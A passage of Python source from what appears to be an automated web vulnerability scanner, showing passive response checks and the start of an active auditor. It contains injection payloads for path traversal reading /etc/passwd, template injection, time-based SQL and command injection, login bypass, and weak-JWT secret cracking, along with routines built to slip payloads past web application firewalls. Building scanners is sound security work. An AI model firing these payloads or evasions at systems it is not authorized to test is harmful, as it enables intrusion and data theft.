    catches: DB errors already present, stack traces, secrets, info disclosure, header/cookie
    hygiene, CORS misconfig. Returns WebFinding objects with concrete evidence."""

    def analyze(self, req: Request, resp: Response) -> list[WebFinding]:
        out: list[WebFinding] = []
        body = resp.text or ""
        low_headers = {k.lower(): v for k, v in (resp.headers or {}).items()}

        def add(cat, sev, evi, tech="passive", conf=0.7, verified=False, param=""):
            out.append(WebFinding(cat, sev, resp.url or req.url, param, evi, tech, conf, verified))

        m = _SQL_ERRORS.search(body)
        if m:
            add("sqli", "high", f"SQL error string present in the response: '{m.group(0)[:80]}' "
                "— the endpoint leaks DB errors; likely SQL-injectable.", "passive-error", 0.6)
        m = _STACK_TRACES.search(body)
        if m:
            add("info_disclosure", "medium", f"Stack trace / verbose error leaked: '{m.group(0)[:80]}'.",
                "passive", 0.7)
        m = _SECRETS.search(body)
        if m:
            add("secret_exposure", "high", f"Secret-looking token in the response: '{m.group(0)[:20]}...'.",
                "passive", 0.7)
        # info disclosure — only flag private IPs / emails that appear in a small response
        # or in headers (avoid noise on huge pages of user content)
        loc = low_headers.get("location", "")
        if _PRIVATE_IP.search(loc):
            add("info_disclosure", "low", f"Internal IP disclosed in Location header: {loc[:80]}", "passive", 0.8)
        # server / tech banner
        server = low_headers.get("server", "")
        powered = low_headers.get("x-powered-by", "") or low_headers.get("x-aspnet-version", "")
        if server or powered:
            add("info_disclosure", "info", f"Tech/version banner: server='{server}' powered='{powered}'.",
                "passive", 0.9)
        # security headers (only meaningful on an HTML document)
        ctype = low_headers.get("content-type", "")
        if "html" in ctype:
            for h, msg in SECURITY_HEADERS.items():
                if h not in low_headers:
                    add("headers", "low", msg, "passive", 0.9)
        # cookie hygiene
        setck = low_headers.get("set-cookie", "")
        if setck:
            flags = setck.lower()
            if "httponly" not in flags:
                add("headers", "low", f"Set-Cookie without HttpOnly: {setck[:80]}", "passive", 0.85)
            if "secure" not in flags and (resp.url or "").startswith("https"):
                add("headers", "low", f"Set-Cookie without Secure over HTTPS: {setck[:80]}", "passive", 0.85)
        # CORS misconfig — reflected origin with credentials
        acao = low_headers.get("access-control-allow-origin", "")
        acac = low_headers.get("access-control-allow-credentials", "")
        if acao == "*" and acac.lower() == "true":
            add("cors", "medium", "ACAO:* together with Allow-Credentials:true (invalid+risky config).",
                "passive", 0.8)
        elif acao and acao not in ("*", "null") and acac.lower() == "true":
            add("cors", "high", f"CORS trusts a specific origin with credentials (ACAO={acao[:60]}); "
                "if this reflects the request Origin it is exploitable.", "passive", 0.6)

        url = resp.url or req.url
        is_https = url.startswith("https")
        host = _url.urlparse(url).netloc

        # --- serialized objects / deserialization surface ---
        if _SERIALIZED.search(body):
            add("deserialization", "high", "Serialized object (Java/PHP/.NET ViewState/pickle) in the "
                "response — insecure-deserialization surface; test the sink.", "passive", 0.5)
        if "__viewstate" in body.lower():
            add("info_disclosure", "info", "ASP.NET __VIEWSTATE present — verify MAC/encryption "
                "(deserialization_test) before trusting it.", "passive", 0.6)
        # --- disclosures ---
        m = _DB_CONNSTR.search(body)
        if m:
            add("info_disclosure", "medium", f"Database connection string disclosed: '{m.group(0)[:60]}...'.",
                "passive", 0.7)
        if _SOURCE_DISC.search(body) and "text/html" not in ctype:
            add("info_disclosure", "low", "Server-side source code appears to be disclosed (raw script tags).",
                "passive", 0.55)
        if _DIR_LISTING.search(body):
            add("info_disclosure", "info", "Directory listing is enabled.", "passive", 0.85)
        emails = set(_EMAIL.findall(body))
        if len(emails) >= 3:
            add("info_disclosure", "info", f"{len(emails)} email addresses disclosed (e.g. {list(emails)[0]}).",
                "passive", 0.7)
        if _SSN.search(body):
            add("info_disclosure", "medium", "US SSN-format value disclosed in the response.", "passive", 0.5)
        for cc in _CC.findall(body):
            if _luhn_ok(cc):
                add("info_disclosure", "medium", f"Luhn-valid card number disclosed (…{cc[-4:]}).", "passive", 0.6)
                break
        if _PRIVATE_IP.search(body) and len(body) < 40000:
            add("info_disclosure", "info", "Internal/private IP disclosed in the response body.", "passive", 0.6)
        # --- URL / path artefacts ---
        path = _url.urlparse(url).path.lower()
        if path.endswith("/robots.txt") and resp.status == 200:
            add("info_disclosure", "info", "robots.txt is present (may reveal hidden paths).", "passive", 0.9)
        if re.search(r"(swagger|openapi)[-.]?(?:json|yaml|ui)|\"swagger\"\s*:|\"openapi\"\s*:", body[:4000], re.I) \
                or "swagger" in path or "openapi" in path:
            add("info_disclosure", "info", "OpenAPI/Swagger definition found — enumerates the API surface.", "passive", 0.7)
        if "graphql" in path or "__schema" in body or "\"data\":{\"__typename\"" in body:
            add("graphql", "low", "GraphQL endpoint detected — test introspection / field suggestions.", "passive", 0.6)
        # --- password / session hygiene ---
        if re.search(r'type=["\']?password', body, re.I) and not is_https:
            add("auth", "high", "Password field submitted over cleartext HTTP (no TLS).", "passive", 0.8)
        if _PASS_PARAM.search(url):
            add("auth", "low", "Password submitted in the URL query string.", "passive", 0.8, param="password")
        if _SESSION_URL.search(url):
            add("session", "medium", "Session token / auth value carried in the URL (leaks via logs/Referer).",
                "passive", 0.7)
        # --- more cookie hygiene ---
        if setck:
            fl = setck.lower()
            if "samesite" not in fl:
                add("headers", "low", "Set-Cookie without SameSite (CSRF surface).", "passive", 0.8)
            md = re.search(r"domain=\.([a-z0-9.\-]+)", fl)
            if md:
                add("headers", "low", f"Cookie scoped to a parent domain (.{md.group(1)}).", "passive", 0.7)
            if re.search(r"(pass|pwd|secret)=", fl):
                add("session", "medium", "A password/secret-looking value is set in a cookie.", "passive", 0.6)
        # --- transport / content ---
        if is_https and "strict-transport-security" not in low_headers:
            add("headers", "low", "HSTS not enforced on an HTTPS response.", "passive", 0.85)
        if is_https and re.search(r'(?:src|href)=["\']http://', body):
            add("info_disclosure", "info", "Mixed content: an HTTPS page loads resources over HTTP.", "passive", 0.7)
        if "html" in ctype and not re.search(r'charset=', ctype) and not re.search(r'<meta[^>]+charset', body[:2000], re.I):
            add("info_disclosure", "info", "HTML response does not specify a charset.", "passive", 0.7)
        if is_https:
            cc_h = low_headers.get("cache-control", "").lower()
            if cc_h and "no-store" not in cc_h and ("public" in cc_h or "max-age" in cc_h):
                add("info_disclosure", "info", "Cacheable HTTPS response (may cache sensitive content).", "passive", 0.6)
        for m2 in re.finditer(r'<script[^>]+src=["\']https?://([a-z0-9.\-]+)', body, re.I):
            if m2.group(1) != host and "cdn" not in m2.group(1):
                add("info_disclosure", "info", f"Cross-domain script include from {m2.group(1)} (supply-chain).",
                    "passive", 0.6)
                break
        # --- extra security headers (HTML docs) ---
        if "html" in ctype:
            for h, msg in _EXTRA_HEADERS.items():
                if h not in low_headers:
                    add("headers", "info", msg, "passive", 0.7)
        # --- CSP CONTENT analysis (when a policy IS present) — weak directives blunt XSS defence ---
        csp = low_headers.get("content-security-policy", "")
        if not csp and "html" in ctype:
            mcsp = re.search(r'<meta[^>]+http-equiv=["\']content-security-policy["\'][^>]*'
                             r'content=["\']([^"\']+)', body, re.I)
            csp = mcsp.group(1) if mcsp else ""
        if csp:
            cl = csp.lower()
            weak = []
            if "unsafe-inline" in cl and ("script-src" in cl or "default-src" in cl):
                weak.append("script-src allows 'unsafe-inline'")
            if "unsafe-eval" in cl:
                weak.append("'unsafe-eval' permitted")
            if re.search(r"(?:script-src|default-src)[^;]*(?:\s|:)\*(?![\w.-])", cl):
                weak.append("wildcard * in script/default-src")
            if "object-src" not in cl and "default-src" not in cl:
                weak.append("no object-src/default-src fallback")
            if re.search(r"script-src[^;]*\bhttp:", cl):
                weak.append("script-src allows cleartext http:")
            if weak:
                sev = "medium" if any(("unsafe-inline" in w or "wildcard" in w) for w in weak) else "low"
                add("csp", sev, "Weak Content-Security-Policy: " + "; ".join(weak)
                    + " — reduces XSS mitigation.", "passive", 0.7)
        # --- insecure / lax forms (HTML docs) ---
        if "html" in ctype:
            for fm in re.finditer(r'<form\b[^>]*>', body, re.I):
                am = re.search(r'action\s*=\s*["\']?([^"\'\s>]+)', fm.group(0), re.I)
                action = am.group(1) if am else ""
                if is_https and action.startswith("http://"):
                    add("insecure_form", "medium", f"Form submits over cleartext HTTP from an HTTPS page "
                        f"(action={action[:80]}) — credentials/data exposed in transit.", "passive", 0.8)
                elif action.startswith("http"):
                    ahost = _url.urlparse(action).netloc
                    if ahost and ahost != host:
                        add("insecure_form", "low", f"Form posts to a different host ({ahost}) — verify it is "
                            "trusted (data exfiltration surface).", "passive", 0.5)
            pw = re.search(r'<input\b[^>]*type=["\']?password[^>]*>', body, re.I)
            if pw and not re.search(r'autocomplete\s*=\s*["\']?(?:off|new-password)', pw.group(0), re.I):
                add("auth", "low", "Password field without autocomplete=off/new-password (browser may cache it).",
                    "passive", 0.5)
        # --- vulnerable client-side libraries (retire.js-style) ---
        for name, rx, safe, note in _JS_VULN:
            m = rx.search(body)
            if m:
                ver = _ver_tuple(m.group(1))
                if ver and ver < safe:
                    add("vulnerable_library", "medium", f"Outdated {name} {m.group(1)} (< "
                        f"{'.'.join(map(str, safe))}): {note}.", "passive", 0.6)
        # --- JWT weakness analysis (Set-Cookie + body) — decode, crack weak HS secret, flag none/exp ---
        seen_jwt: set = set()
        for jm in _JWT_RE.finditer((low_headers.get("set-cookie", "") or "") + "\n" + body):
            tok = jm.group(0)
            if tok in seen_jwt:
                continue
            seen_jwt.add(tok)
            parts = tok.split(".")
            if len(parts) != 3:
                continue
            hdr = _b64url_json(parts[0])
            if not isinstance(hdr, dict) or "alg" not in hdr:
                continue
            alg = str(hdr.get("alg", ""))
            payload = _b64url_json(parts[1])
            payload = payload if isinstance(payload, dict) else {}
            if alg.lower() == "none":
                add("jwt", "high", "JWT uses alg:none (unsigned) — forge arbitrary claims / auth bypass.",
                    "passive", 0.8, verified=True)
            elif alg.upper() in _HS_ALGS:
                secret = _crack_jwt_secret(parts[0] + "." + parts[1], parts[2], alg)
                if secret:
                    add("jwt", "critical", f"JWT signed with a weak/known {alg} secret '{secret}' — "
                        "forge any token (full authentication bypass).", "secret-crack", 0.95, verified=True)
            elif alg.upper().startswith(("RS", "ES", "PS")):
                add("jwt", "info", f"JWT uses asymmetric {alg}; test alg-confusion (RS256->HS256) and "
                    "kid / jku / x5u header injection.", "passive", 0.5)
            if "exp" not in payload:
                add("jwt", "low", f"JWT ({alg}) has no exp claim — the token never expires.", "passive", 0.6)
        return out


# ── active auditor (Layer 2) ────────────────────────────────────────────────
def _volatile_stripped_len(text: str) -> int:
    """Response 'signature size' with volatile bits removed (whitespace, digits, long hex
    tokens like CSRF/session values) so a boolean-diff isn't fooled by timestamps/tokens."""
    return len(re.sub(r"\s+|\d+|[A-Fa-f0-9]{16,}", "", text or ""))


def _close(a: int, b: int, tol: float = 0.02, floor: int = 24) -> bool:
    return abs(a - b) <= max(floor, tol * max(a, b, 1))


def _value_score(v: str) -> int:
    """Rank a candidate original value for testability: a real numeric id gives the cleanest
    boolean/quote differential; '0' and empty values often hit an empty/invalid record."""
    v = (v or "").strip()
    if not v:
        return 0
    if v == "0":
        return 1
    if v.isdigit():
        return 3
    return 2


# LFI file-content signatures (Linux + Windows) — proof the file was actually read.
_LFI_PROBES = [
    ("../../../../../../../../etc/passwd", re.compile(r"root:.*?:0:0:", re.S)),
    ("....//....//....//....//....//etc/passwd", re.compile(r"root:.*?:0:0:", re.S)),
    ("..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", re.compile(r"root:.*?:0:0:", re.S)),
    (r"..\..\..\..\..\..\windows\win.ini", re.compile(r"\[extensions\]|\[fonts\]|16-bit app support", re.I)),
    ("php://filter/convert.base64-encode/resource=index", re.compile(r"[A-Za-z0-9+/]{80,}={0,2}")),
]

# SSTI: unique product so a natural "49" on the page can't cause a false positive.
_SSTI_PROBES = [
    ("${1337*7331}", "freemarker/mako/JSP-EL"),
    ("{{1337*7331}}", "jinja2/twig"),
    ("#{1337*7331}", "ruby/JSF-EL/thymeleaf"),
    ("<%=1337*7331%>", "erb/asp"),
    ("${{1337*7331}}", "smarty/handlebars"),
    ("%{1337*7331}", "ognl/struts2"),                 # Expression Language / OGNL
    ("@(1337*7331)", "razor"),
    ("#set($z=1337*7331)${z}", "velocity"),
    ("[[${1337*7331}]]", "thymeleaf-inline"),
    ("{@math key='x'|1337*7331}", "dustjs"),
]
_SSTI_RESULT = "9801547"          # 1337*7331 = 9801547 (must be the TRUE product, else dead check)

# server-side CODE injection (language eval sinks) — time-based blind, control(0s) vs slow(9s).
# Distinct from _cmdi (OS shell metacharacters) and _sqli (DB sleep): these hit a PHP/Ruby/Perl/
# Python eval()-style sink where the injected LANGUAGE code (not a shell command) runs.
_CODE_SLEEP = [
    # PHP/Python eval-sink sleeps only — a bare `;sleep N;` (perl/ruby/shell) is already covered by
    # _cmdi (OS command injection), so it is intentionally omitted here to avoid duplicate findings.
    ("';sleep(0);'",  "';sleep(9);'",  "php"),
    ('";sleep(0);"',  '";sleep(9);"',  "php"),
    ("'+__import__('time').sleep(0)+'", "'+__import__('time').sleep(9)+'", "python-eval"),
    ('"+__import__(\'time\').sleep(0)+"', '"+__import__(\'time\').sleep(9)+"', "python-eval"),
]

# time-based sleep payloads per DBMS / shell (used with a control differential).
_SQL_SLEEP = {
    "ctrl": ["' AND SLEEP(0)-- -", "'; WAITFOR DELAY '0:0:0'--", "' AND pg_sleep(0)-- -"],
    "slow": ["' AND SLEEP(5)-- -", "'; WAITFOR DELAY '0:0:5'--", "' AND pg_sleep(5)-- -"],
}
_CMD_TIME = [";sleep 5", "|sleep 5", "$(sleep 5)", "`sleep 5`", "& ping -n 6 127.0.0.1 &"]

_REDIRECT_PARAMS = {"url", "next", "return", "returnurl", "return_url", "redirect", "redirecturl",
                    "redirect_uri", "dest", "destination", "goto", "continue", "returnto", "return_to",
                    "r", "u", "link", "target", "out", "view", "to", "checkout_url", "callback"}
_SSRF_PARAMS = {"url", "uri", "path", "dest", "redirect", "callback", "webhook", "image", "img", "src",
                "source", "target", "proxy", "fetch", "load", "host", "port", "to", "out", "file",
                "document", "feed", "site", "domain", "page", "link", "open", "next", "data", "reference"}
_LDAP_ERRORS = re.compile(r"javax\.naming|LDAPException|com\.sun\.jndi|Invalid DN syntax|"
                          r"supplied argument is not a valid ldap|ldap_search|"
                          r"Bad search filter|Protocol error occurred", re.IGNORECASE)
_XPATH_ERRORS = re.compile(r"XPathException|MSXML.*80004005|xmlXPathEval|Expression must evaluate to a node-set|"
                           r"SimpleXMLElement::xpath|XPath error|Error in xpath|xpath_eval", re.IGNORECASE)
# mail-context params — where a CRLF+Bcc injection could smuggle an SMTP header.
_MAIL_PARAMS = {"email", "mail", "e-mail", "to", "from", "recipient", "rcpt", "cc", "bcc", "sender",
                "reply_to", "replyto", "reply-to", "subject", "contact", "notify", "sendto"}
# XML parser errors — a structure-breaking payload that trips one means the value is embedded in a
# server-side XML document (XML injection).
_XML_ERRORS = re.compile(r"not well-formed|XML parsing error|SAXParse|xmlParseEntityRef|org\.xml\.sax|"
                         r"lxml\.etree\.XMLSyntaxError|System\.Xml\.XmlException|premature end of data|"
                         r"Opening and ending tag mismatch|expected '>'|"
                         r"error on line \d+ at column|junk after document element", re.IGNORECASE)
# Only tokens that appear in an ACTUAL metadata RESPONSE BODY — never in the request URL we inject.
# (Dropped 'computeMetadata' and 'meta-data/hostname': those are payload-URL path fragments, so a plain
# reflection of our injected URL matched them and produced phantom SSRF on every mined param.)
_SSRF_META = re.compile(r"ami-id|instance-id|iam/security-credentials|placement/availability|"
                        r"\"project(?:Id)?\"|security-credentials|accessKeyId|SecretAccessKey",
                        re.IGNORECASE)
# NoSQL (Mongo/Couch/Redis/etc.) parser/driver errors — distinct from _SQL_ERRORS so a Mongo app
# isn't mislabelled as SQL injection.
_NOSQL_ERRORS = re.compile(
    r"MongoError|MongoServerError|BSONError|CastError|E11000|"
    r"\$where|\$regex|\$gt\b|com\.mongodb|mongoose|"
    r"CouchDB|couchbase|redis\.exceptions|WRONGTYPE|"
    r"unexpected token.*JSON|SyntaxError:.*JSON\.parse|"
    r"Cannot read propert(?:y|ies).* of (?:null|undefined)", re.IGNORECASE)
# form-field names that indicate an anti-CSRF token is present on a POST form.
_CSRF_TOKEN_FIELD = re.compile(
    r"csrf|xsrf|_token\b|authenticity_token|__requestverificationtoken|nonce|anti.?forgery|"
    r"csrfmiddlewaretoken|_csrf|form_key|synchronizer", re.IGNORECASE)
# WAF/block page signatures (in addition to _BLOCK_STATUS) — used to decide when to retry a
# payload with an evasion encoding.
_WAF_SIG = re.compile(r"access denied|request (?:blocked|rejected|unsuccessful)|mod_security|modsecurity|"
                      r"web application firewall|attention required|cloudflare|incapsula|"
                      r"akamai|not acceptable|blocked by|malicious|suspicious activity", re.IGNORECASE)


def _sql_comment(s: str) -> str:
    # replace spaces with SQL inline comments — survives transport encoding and evades naive
    # "keyword + space" WAF signatures ( ' OR 1=1  ->  '/**/OR/**/1=1 ).
    return s.replace(" ", "/**/")


def _mixcase(s: str) -> str:
    # toggle case of letters — evades case-sensitive keyword blocklists (UNION -> UnIoN).
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))


# payload MUTATIONS tried, in order, when the raw payload is WAF-blocked. These mutate the SQL text
# itself (not transport encoding, which mutate() already applies to query/body values), so they
# actually reach the database parser while dodging keyword/space signatures.
_EVASIONS = (("inline-comment", _sql_comment), ("mixed-case", _mixcase),
             ("comment+case", lambda s: _mixcase(_sql_comment(s))))
# XXE in-band proof: a local file read via an external entity that surfaces in the response.
_XXE_FILE_RE = re.compile(r"root:.*?:0:0:|daemon:.*?:/usr/sbin|\[fonts\]|\[extensions\]|"
                          r"for 16-bit app support|\[boot loader\]", re.IGNORECASE)
# unkeyed request headers a caching layer commonly forwards to the origin but does NOT include in
# the cache key — reflecting one into a cached response is web cache poisoning.
_CACHE_HEADERS = ("X-Forwarded-Host", "X-Forwarded-Scheme", "X-Forwarded-Proto", "X-Host",
                  "X-Forwarded-Server", "X-Original-URL", "X-Rewrite-URL", "X-Forwarded-Prefix")
# object-id-looking parameter names — BOLA/IDOR candidates (adjacent id enumeration).
_ID_PARAM = re.compile(r"(?:^|_)(id|uid|guid|uuid|pid|oid|sid|rid|aid|no|num|ref|key|"
                       r"account|acct|order|user|customer|client|invoice|doc|file|record|"
                       r"item|product|profile|group|team|org|company|ticket|message|msg|"
                       r"post|comment|node|object)s?(?:_?id)?$", re.IGNORECASE)
# numeric params that are NOT object ids (pagination / sizing / dates) — excluded to cut BOLA FPs.
_NON_ID_NUMERIC = frozenset((
    "page", "offset", "limit", "size", "count", "per_page", "perpage", "page_size", "pagesize",
    "start", "skip", "top", "rows", "from", "to", "max", "min", "year", "month", "day", "qty",
    "quantity", "amount", "price", "version", "v", "ver", "width", "height", "w", "h", "zoom",
    "lat", "lng", "lon", "timestamp", "ts", "time", "step", "index", "idx", "pageno", "pagenum"))


class ActiveAuditor:
    """Send crafted payloads to each insertion point and CONFIRM vulnerabilities by evidence:
    a new DB error, a boolean/timing differential, file contents returned, an evaluated math
    expression, or an out-of-band callback. This is the deterministic heart Burp calls "active
    scan" — the AI no longer has to hand-craft any of it."""

    # which insertion-point kinds are worth heavy testing (headers/cookies get lighter coverage)
    HEAVY_KINDS = ("query", "body", "path")

    def __init__(self, client: HttpClient, oob=None, time_checks: bool = True,
                 max_points: int = 60):
        self.client = client
        self.oob = oob                    # optional Collaborator-like adapter (Layer 3 wires it)
        self.time_checks = time_checks
        self.max_points = max_points
        self._n = 0
        self._oast_pending: list = []     # (token, WebFinding-template) for correlate()
        self._xxe_seen: set = set()       # XXE/host-header/cache are per-ENDPOINT — run once per URL
        self._hosthdr_seen: set = set()
        self._cache_seen: set = set()
        self._csrf_seen: set = set()      # CSRF is per-FORM — evaluate a POST form once
        self._massassign_seen: set = set()  # mass-assignment is per-JSON-request — evaluate once

    def _canary(self) -> str:
        self._n += 1
        return f"zqxj{self._n}z"

    def _blocked(self, r) -> bool:
        """A response that looks WAF/block-page rejected (status or body signature)."""
        return (not getattr(r, "status", 0)) or (r.status in _BLOCK_STATUS) or bool(_WAF_SIG.search(r.text or ""))

    def _raw_query_req(self, ip: "InsertionPoint", raw_value: str) -> "Request":
        """A GET Request with ip.name = raw_value spliced RAW into the query (no re-encoding), so a
        PRE-ENCODED WAF-evasion payload (%2527, &#x27;) reaches the server intact — InsertionPoint.mutate
        would otherwise urlencode it again and defeat the evasion."""
        p = _url.urlparse(ip.base.url)
        parts, replaced = [], False
        for k, v in _url.parse_qsl(p.query, keep_blank_values=True):
            if k == ip.name:
                parts.append(f"{k}={raw_value}")
                replaced = True
            else:
                parts.append(f"{k}={_url.quote(v, safe='')}")
        if not replaced:
            parts.append(f"{ip.name}={raw_value}")
        return Request(method=ip.base.method, url=p._replace(query="&".join(parts)).geturl(),
                       headers=dict(ip.base.headers), body=ip.base.body, content_type=ip.base.content_type)

    async def _send_evasive(self, ip: "InsertionPoint", suffix: str):
        """Send `original+suffix`; if the response looks WAF-BLOCKED, RETRY with encoded/obfuscated
        variants of the payload (real WAF evasion — %2527 / &#x27; / mixed-case / comment forms) and
        return the first NON-blocked response so the vuln check can still fire. Query payloads are
        spliced RAW so pre-encoded variants survive; other kinds fall back to mutate. Returns the
        blocked response only if every variant is blocked too."""
        r = await self.client.send(ip.mutate(suffix, mode="append"))
        if not self._blocked(r):
            return r
        try:
            from agenticscanner.scanners.payload_mutations import mutations_with_names
        except Exception:
            return r
        for _name, mvar in mutations_with_names(ip.original + suffix):
            req = self._raw_query_req(ip, mvar) if ip.kind == "query" else ip.mutate(mvar, mode="replace")
            r2 = await self.client.send(req)
            if not self._blocked(r2):
                logger.info(f"[web_audit] WAF-evasion: '{_name}' encoding bypassed the block on "
                            f"{ip.name!r} @ {ip.base.url}")
                return r2
        return r

    def _is_auth_point(self, ip: InsertionPoint) -> bool:
        """Only probe OR-based login bypass on a plausible AUTH form: a body field whose name looks
        like a credential, OR any sibling body field that is a password field. This keeps search /
        comment / newsletter / filter inputs from being mislabelled as an 'auth bypass'."""
        if _AUTH_FIELD.search(ip.name or ""):
            return True
        try:
            for pp in enumerate_insertion_points(ip.base, include_headers=False):
                if pp.kind == "body" and _PW_FIELD.search(pp.name or ""):
                    return True
        except Exception:
            pass
        return False

    # -- SQL injection: error → boolean → time -------------------------------
    async def _sqli(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        base_has_err = bool(_SQL_ERRORS.search(base.text))
        base_sig = _volatile_stripped_len(base.text)
        # error-based — reuse the single-quote probe for the quote-differential below. WAF-evasive:
        # a blocked quote is retried with %27/%2527/&#x27;/… so a WAF that filters a bare quote is
        # bypassed instead of hiding the injection.
        r_quote = await self._send_evasive(ip, "'")
        for r, ch in [(r_quote, "'")] + [(None, c) for c in ("\"", "')", "\\")]:
            if r is None:
                r = await self._send_evasive(ip, ch)
            if r.status and _SQL_ERRORS.search(r.text) and not base_has_err:
                m = _SQL_ERRORS.search(r.text)
                return [WebFinding("sqli", "high", ip.base.url, ip.name,
                        f"error-based: appending {ch!r} produced a DB error: '{m.group(0)[:90]}'.",
                        "error-based", 0.9, verified=True)]
        # status-transition — a lone quote that flips a 2xx baseline to a 5xx server error, reverted
        # by a balanced '', is a broken SQL query surfacing as HTTP 500. MANY real stacks (IIS/ASP
        # custom errors, hardened apps) return a GENERIC 500 with NO SQL text and NO usable size-diff,
        # so both the error-string and size paths miss it — this status flip is the reliable general
        # signal. (This is exactly why showforum.asp?id / showthread.asp?id — 200 then 500 on a quote —
        # were reported only as IDOR: the size-diff never fired on the erroring page.)
        if (ip.kind in self.HEAVY_KINDS and base.status and 200 <= base.status < 400
                and r_quote.status and 500 <= r_quote.status < 600 and not base_has_err):
            # A lone quote broke a 2xx page into a 5xx. Confirm it's SQL (not an app that 5xx's on any
            # junk) with a restore that returns to baseline. Two contexts: '' balances a STRING param
            # (x='1''' ok); " AND 1=1" balances a NUMERIC param (id=1' breaks, id=1 AND 1=1 runs and
            # returns the SAME row → injectable). Numeric restore also checks the body ~ baseline so a
            # generic 200 error page can't pass. Covers showforum/showthread id that '' alone missed.
            for restore, need_sig in (("''", False), (" AND 1=1", True)):
                rb = await self.client.send(ip.mutate(ip.original + restore))
                if not (rb.status and 200 <= rb.status < 400):
                    continue
                if need_sig and not _close(_volatile_stripped_len(rb.text), base_sig, tol=0.2, floor=200):
                    continue
                return [WebFinding("sqli", "high", ip.base.url, ip.name,
                        f"quote breaks the query (HTTP {base.status}->{r_quote.status}); '{restore.strip()}' "
                        f"restores it (HTTP {rb.status}) — SQL injection confirmed (status-differential).",
                        "quote-diff", 0.9, verified=True)]
        # quote-differential — an odd quote breaks the query (response changes a lot) and a
        # balanced pair restores it. Reliable even when NO error string is shown (testaspnet:
        # id=2' returns a blank page, id=2'' returns the article again).
        if base.status and ip.kind in self.HEAVY_KINDS and base_sig > 200:
            qsig = _volatile_stripped_len(r_quote.text)
            if r_quote.status and abs(qsig - base_sig) > max(200, 0.25 * base_sig):
                rb = await self.client.send(ip.mutate(ip.original + "''"))
                if _close(_volatile_stripped_len(rb.text), base_sig, tol=0.12, floor=200):
                    return [WebFinding("sqli", "high", ip.base.url, ip.name,
                            f"quote-differential: appending a single quote changed the response "
                            f"(sig {base_sig}->{qsig}) and a balanced '' restored it (sig "
                            f"{_volatile_stripped_len(rb.text)}) — SQL injection confirmed.",
                            "quote-diff", 0.85, verified=True)]
        # boolean-based (numeric + string contexts)
        if base.status and ip.kind in self.HEAVY_KINDS:
            def _bool_hit(rt, rf, t_suf, f_suf, tech):
                if not (rt.status and rf.status):
                    return None
                # BOTH probes must be genuine (non-blocked) responses. A 429/403/WAF page on EITHER
                # side is rate-limiting/blocking NOISE, not SQL boolean logic — this is the true root
                # of the brokencrystals phantom SQLi: rapid probes hit 429 and a 200-vs-429 size delta
                # looked exactly like a boolean differential. Require the FALSE side (rf) to be a real
                # response with the SAME status as baseline, not just the TRUE side.
                if self._blocked(rt) or self._blocked(rf) or rf.status != base.status:
                    return None
                st, sf = _volatile_stripped_len(rt.text), _volatile_stripped_len(rf.text)
                if (rt.status == base.status and _close(st, base_sig)
                        and not _close(st, sf) and abs(st - sf) > max(48, 0.03 * max(st, sf, 1))):
                    return WebFinding("sqli", "high", ip.base.url, ip.name,
                            f"{tech}: TRUE({t_suf})~baseline(sig={st}~{base_sig}) but "
                            f"FALSE({f_suf}) differs (sig={sf}). Injectable.",
                            tech, 0.85, verified=True)
                return None
            # (true, false, CONFIRM-true, CONFIRM-false) — the confirm pair uses DIFFERENT constants.
            # A genuine boolean SQLi satisfies true~baseline / false!=baseline for BOTH pairs; a
            # content-driven false positive on a static-ish endpoint (the /manifest.json & /css phantom
            # SQLi — where appended text changes the response size but does NOT follow SQL boolean logic)
            # will NOT reproduce the pattern with 7=7 / 7=8, so it is discarded instead of reported.
            _pairs = ((" AND 1=1", " AND 1=2", " AND 7=7", " AND 7=8"),
                      ("' AND '1'='1", "' AND '1'='2", "' AND '7'='7", "' AND '7'='8"),
                      ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2", "\" AND \"7\"=\"7", "\" AND \"7\"=\"8"))
            bool_blocked = False

            async def _try_bool(mut, tech):
                nonlocal bool_blocked
                for t_suf, f_suf, ct, cf in _pairs:
                    rt = await self.client.send(ip.mutate(ip.original + mut(t_suf)))
                    rf = await self.client.send(ip.mutate(ip.original + mut(f_suf)))
                    if self._blocked(rt) or self._blocked(rf):
                        bool_blocked = True
                    hit = _bool_hit(rt, rf, mut(t_suf), mut(f_suf), tech)
                    if not hit:
                        continue
                    # CONFIRM: the differently-numbered pair must show the SAME true~baseline/false!=base
                    # pattern, else the first diff was content-driven (not SQL) → false positive.
                    rct = await self.client.send(ip.mutate(ip.original + mut(ct)))
                    rcf = await self.client.send(ip.mutate(ip.original + mut(cf)))
                    if _bool_hit(rct, rcf, mut(ct), mut(cf), tech):
                        return hit
                    logger.debug(f"[web_audit] boolean SQLi on {ip.name} NOT confirmed by 7=7/7=8 pair "
                                 f"— discarding as content-driven false positive")
                return None

            _res = await _try_bool(lambda s: s, "boolean-based")
            if _res:
                return [_res]
            # WAF-evasion fallback (additive — only when a raw boolean probe was BLOCKED, so it never
            # changes the verdict above): retry with SQL-comment / case mutations that dodge naive
            # keyword+space WAF signatures while still reaching the DB parser. Same confirm requirement.
            if bool_blocked:
                for enc_name, mut in _EVASIONS:
                    _res = await _try_bool(mut, f"boolean-based/{enc_name}")
                    if _res:
                        return [_res]
        # login-bypass (OR-based): AND-boolean/quote-diff MISS auth forms because both a true and a
        # false test still FAIL the login and return the same page. An OR-injection that actually
        # AUTHENTICATES yields a redirect / new Set-Cookie / different page vs a deliberately-bad
        # login (this is what the CTF /login.php usr param needed). Hardened against false positives:
        #   * gated to plausible AUTH forms only (_is_auth_point) — not search/comment/filter fields;
        #   * a new session cookie or a login-shaped first-hop status change is a CONFIRMED bypass
        #     (redirect-chain aware, so 302->dashboard is not flattened by follow_redirects);
        #   * a flip INTO a WAF/validation status (_BLOCK_STATUS / 5xx) is NOT an auth signal;
        #   * a size-only difference is reported UNVERIFIED, and only after a stability control
        #     (two bad logins agree) plus a reproduction (the winning payload repeats) — a mere size
        #     delta can be a block/validation page, so the engine must prove it with a real login.
        if ip.kind == "body" and self._is_auth_point(ip):
            bad1 = await self.client.send(ip.mutate("zzq" + self._canary() + "no"))
            bad2 = await self.client.send(ip.mutate("zzq" + self._canary() + "no"))
            b1, b2 = _volatile_stripped_len(bad1.text), _volatile_stripped_len(bad2.text)
            # the plain failed login must itself be a normal (non-blocked) response for signals to
            # mean anything; if the endpoint blocks even that, bail.
            bad_ok = bool(bad1.status) and bad1.first_status < 400 and bool(bad2.status)
            stable = bad_ok and _close(b1, b2, tol=0.05, floor=40)   # steady page => size is signal
